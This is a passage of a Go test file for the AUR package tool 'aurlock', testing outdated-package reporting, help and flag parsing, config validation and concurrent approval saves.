			t.Fatalf("expected %s to be clean_bump=true, got %+v", want, rep.Packages[i])
		}
	}
}

func TestOutdatedSkipsDeletedAndReparentedPackages(t *testing.T) {
	h := newHarness(t)

	// 1. Healthy outdated package.
	c1 := h.publish("goodpkg", "1.0-1", 60*24*time.Hour, withSum(hex64("1")))
	h.approve("goodpkg", c1, "1.0-1", false)
	h.markInstalled("goodpkg", "goodpkg", c1, "1.0-1")
	c2 := h.publish("goodpkg", "1.1-1", 60*24*time.Hour, withSum(hex64("a")))

	// 2. Deleted AUR package: absent from RPC info, empty bare git repo (matching live AUR exit-0 empty ls-remote).
	goneBare := filepath.Join(h.aur.Dir, "repos", "gonepkg.git")
	if out, err := exec.Command("git", "init", "-q", "--bare", "-b", "master", goneBare).CombinedOutput(); err != nil {
		t.Fatalf("git init bare: %v\n%s", err, out)
	}
	h.markInstalled("gonepkg", "gonepkg", hex64("3")[:40], "1.0-1")

	// 3. Reparented package: installed under old-base, now lives under new-base in RPC.
	oldBase := filepath.Join(h.aur.Dir, "repos", "old-base.git")
	if out, err := exec.Command("git", "init", "-q", "--bare", "-b", "master", oldBase).CombinedOutput(); err != nil {
		t.Fatalf("git init bare: %v\n%s", err, out)
	}
	h.aur.SetInfo(testaur.Package{Name: "movedpkg", Base: "new-base", Version: "2.0-1", Maintainer: "someone"})
	h.markInstalled("movedpkg", "old-base", hex64("4")[:40], "1.0-1")

	// Text mode: warns on gonepkg & movedpkg, prints only goodpkg, exits 1 (outdated found).
	code, out, stderr := h.run("", false, "outdated")
	if code != 1 {
		t.Fatalf("outdated text: code=%d stdout=%s stderr=%s", code, out, stderr)
	}
	if !strings.Contains(out, "goodpkg 1.0-1 -> 1.1-1") || strings.Contains(out, "gonepkg") || strings.Contains(out, "movedpkg") {
		t.Fatalf("unexpected text stdout:\n%s", out)
	}
	if !strings.Contains(stderr, "gonepkg: no longer in the AUR, skipping") || !strings.Contains(stderr, "movedpkg: moved from package base old-base to new-base") {
		t.Fatalf("expected skip warnings on stderr, got:\n%s", stderr)
	}

	// JSON mode: succeeds with exit 0 and reports only goodpkg.
	code, out, stderr = h.run("", false, "outdated", "--json")
	if code != 0 {
		t.Fatalf("outdated --json: code=%d stderr=%s", code, stderr)
	}
	var rep outdatedJSONReport
	if err := json.Unmarshal([]byte(out), &rep); err != nil {
		t.Fatalf("unmarshal outdated json: %v\n%s", err, out)
	}
	if len(rep.Packages) != 1 || rep.Packages[0].PkgBase != "goodpkg" || rep.Packages[0].AURCommit != c2 {
		t.Fatalf("unexpected JSON packages: %+v", rep.Packages)
	}

	// Active package in RPC whose git repo has no HEAD must still fail.
	brokenBare := filepath.Join(h.aur.Dir, "repos", "brokenpkg.git")
	if out, err := exec.Command("git", "init", "-q", "--bare", "-b", "master", brokenBare).CombinedOutput(); err != nil {
		t.Fatalf("git init bare: %v\n%s", err, out)
	}
	h.aur.SetInfo(testaur.Package{Name: "brokenpkg", Base: "brokenpkg", Version: "1.0-1", Maintainer: "someone"})
	h.markInstalled("brokenpkg", "brokenpkg", hex64("5")[:40], "1.0-1")
	code, _, stderr = h.run("", false, "outdated", "--json")
	if code == 0 || !strings.Contains(stderr, "no HEAD") {
		t.Fatalf("expected active RPC package with empty repo to fail with no HEAD, code=%d stderr=%s", code, stderr)
	}
}

func TestFirstWorkerErrPrefersRootCauseOverCanceledSibling(t *testing.T) {
	rootCause := errors.New("git ls-remote: 503 Service Unavailable")
	canceledSibling := fmt.Errorf("git ls-remote: %w", context.Canceled)
	got := firstWorkerErr(context.Background(), []error{canceledSibling, nil, rootCause})
	if !errors.Is(got, rootCause) {
		t.Fatalf("firstWorkerErr = %v, want rootCause (%v)", got, rootCause)
	}
}

func TestSubcommandHelpAndFlexFlags(t *testing.T) {
	h := newHarness(t)

	// Write a deliberately broken config.toml to prove --help works without loading config.
	cfgDir := filepath.Join(h.home, ".config", "aurlock")
	if err := os.MkdirAll(cfgDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(cfgDir, "config.toml"), []byte("bogus_key = true\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	subcmds := []struct {
		name      string
		wantUsage string
		wantFlags []string
	}{
		{"install", "usage: aurlock install <pkg>...", nil},
		{"upgrade", "usage: aurlock upgrade [flags]", []string{"--json", "--non-interactive", "--approve-clean", "--tend-bin", "--tend-helper", "--only", "--commit", "--removemake"}},
		{"outdated", "usage: aurlock outdated [--json]", []string{"--json"}},
		{"diff", "usage: aurlock diff [--max-bytes N] [--json] <pkgbase> <commit>", []string{"--max-bytes", "--json", "(default 262144)"}},
		{"advise", "usage: aurlock advise [--json] <pkgbase> <commit>", []string{"--json"}},
		{"approve", "usage: aurlock approve [--network] [--json] <pkgbase> <commit>", []string{"--network", "--json"}},
		{"list", "usage: aurlock list", nil},
		{"forget", "usage: aurlock forget <pkg>...", nil},
	}

	for _, sc := range subcmds {
		for _, argv := range [][]string{{sc.name, "--help"}, {sc.name, "-h"}, {"help", sc.name}} {
			code, stdout, stderr := h.run("", false, argv...)
			if code != 0 {
				t.Errorf("%v: exit %d, want 0 (stderr=%q)", argv, code, stderr)
			}
			if stderr != "" {
				t.Errorf("%v: expected empty stderr, got %q", argv, stderr)
			}
			if !strings.Contains(stdout, sc.wantUsage) {
				t.Errorf("%v: stdout lacks %q:\n%s", argv, sc.wantUsage, stdout)
			}
			for _, fl := range sc.wantFlags {
				if !strings.Contains(stdout, fl) {
					t.Errorf("%v: stdout lacks flag %q:\n%s", argv, fl, stdout)
				}
			}
		}
	}

	// Interspersed --help after positional args prints subcommand usage and exits 0.
	code, stdout, stderr := h.run("", false, "diff", "foo", strings.Repeat("a", 40), "--help")
	if code != 0 || stderr != "" || !strings.Contains(stdout, "usage: aurlock diff") {
		t.Fatalf("interspersed diff --help: code=%d stdout=%q stderr=%q", code, stdout, stderr)
	}

	// After "--", "--help" is strictly positional, not a help request.
	if err := os.Remove(filepath.Join(cfgDir, "config.toml")); err != nil {
		t.Fatal(err)
	}
	code, _, stderr = h.run("", false, "diff", "--", "foo", "--help")
	if code != 2 || !strings.Contains(stderr, "invalid commit") {
		t.Fatalf("diff -- foo --help: code=%d stderr=%q", code, stderr)
	}

	// String/int flag taking "--" as its value is not mistaken for the "--" terminator.
	code, _, stderr = h.run("", false, "diff", "--max-bytes", "--", "foo", strings.Repeat("a", 40))
	if code != 2 || !strings.Contains(stderr, "invalid value \"--\" for flag -max-bytes") {
		t.Fatalf("diff --max-bytes --: code=%d stderr=%q", code, stderr)
	}
	code, _, stderr = h.run("", false, "upgrade", "--only", "--", "--json")
	if code != 2 || !strings.Contains(stderr, "invalid --only package base \"--\"") {
		t.Fatalf("upgrade --only -- --json: code=%d stderr=%q", code, stderr)
	}

	// --help still works with HOME unset.
	t.Setenv("HOME", "")
	code, stdout, stderr = h.run("", false, "upgrade", "--help")
	if code != 0 || stderr != "" || !strings.Contains(stdout, "usage: aurlock upgrade") {
		t.Fatalf("upgrade --help without HOME: code=%d stdout=%q stderr=%q", code, stdout, stderr)
	}

	// Unknown help topic fails cleanly.
	code, _, stderr = h.run("", false, "help", "nosuchcmd")
	if code != 2 || !strings.Contains(stderr, "unknown command") {
		t.Fatalf("help nosuchcmd: code=%d stderr=%q", code, stderr)
	}

	// --version works alongside -version.
	code, stdout, _ = h.run("", false, "--version")
	if code != 0 || stdout != "aurlock test\n" {
		t.Fatalf("--version: code=%d stdout=%q", code, stdout)
	}
}

func TestConfigTOMLStrictAndLegacyWarning(t *testing.T) {
	h := newHarness(t)
	xdgCfg := filepath.Join(t.TempDir(), "xdg-config")
	t.Setenv("XDG_CONFIG_HOME", xdgCfg)
	cfgDir := filepath.Join(xdgCfg, "aurlock")
	if err := os.MkdirAll(cfgDir, 0o755); err != nil {
		t.Fatal(err)
	}

	// 1. Legacy config without config.toml warns on stderr and still succeeds.
	if err := os.WriteFile(filepath.Join(cfgDir, "config"), []byte("ai_cmd = echo old\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	code, _, stderr := h.run("", false, "list")
	if code != 0 || !strings.Contains(stderr, "ignoring legacy config") || !strings.Contains(stderr, "config.toml") {
		t.Fatalf("legacy config warning: code=%d stderr=%q", code, stderr)
	}

	// 2. Unknown key in config.toml fails fast with exit 2 and names the key.
	if err := os.WriteFile(filepath.Join(cfgDir, "config.toml"), []byte("typo_key = 123\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	code, _, stderr = h.run("", false, "list")
	if code != 2 || !strings.Contains(stderr, "unknown config key(s)") || !strings.Contains(stderr, "typo_key") {
		t.Fatalf("unknown config.toml key: code=%d stderr=%q", code, stderr)
	}
}

func TestApprovalsLockSerializesConcurrentSaves(t *testing.T) {
	h := newHarness(t)
	a := &app{Env: Env{Getenv: os.Getenv}}
	if err := a.initState(); err != nil {
		t.Fatal(err)
	}
	const n = 8
	errs := make(chan error, n)
	for i := range n {
		go func(idx int) {
			errs <- a.saveApproval(store.Approval{
				PkgBase:    fmt.Sprintf("pkg-%d", idx),
				Commit:     strings.Repeat(fmt.Sprintf("%x", idx+1), 40),
				Version:    "1.0-1",
				Maintainer: "someone",
				Date:       "2026-10-29",
			})
		}(i)
	}
	for range n {
		if err := <-errs; err != nil {
			t.Fatalf("concurrent saveApproval: %v", err)
		}
	}
	for i := range n {
		name := fmt.Sprintf("pkg-%d", i)
		if _, ok := h.approval(name); !ok {
			t.Fatalf("lost concurrent approval for %s", name)
		}
	}
}
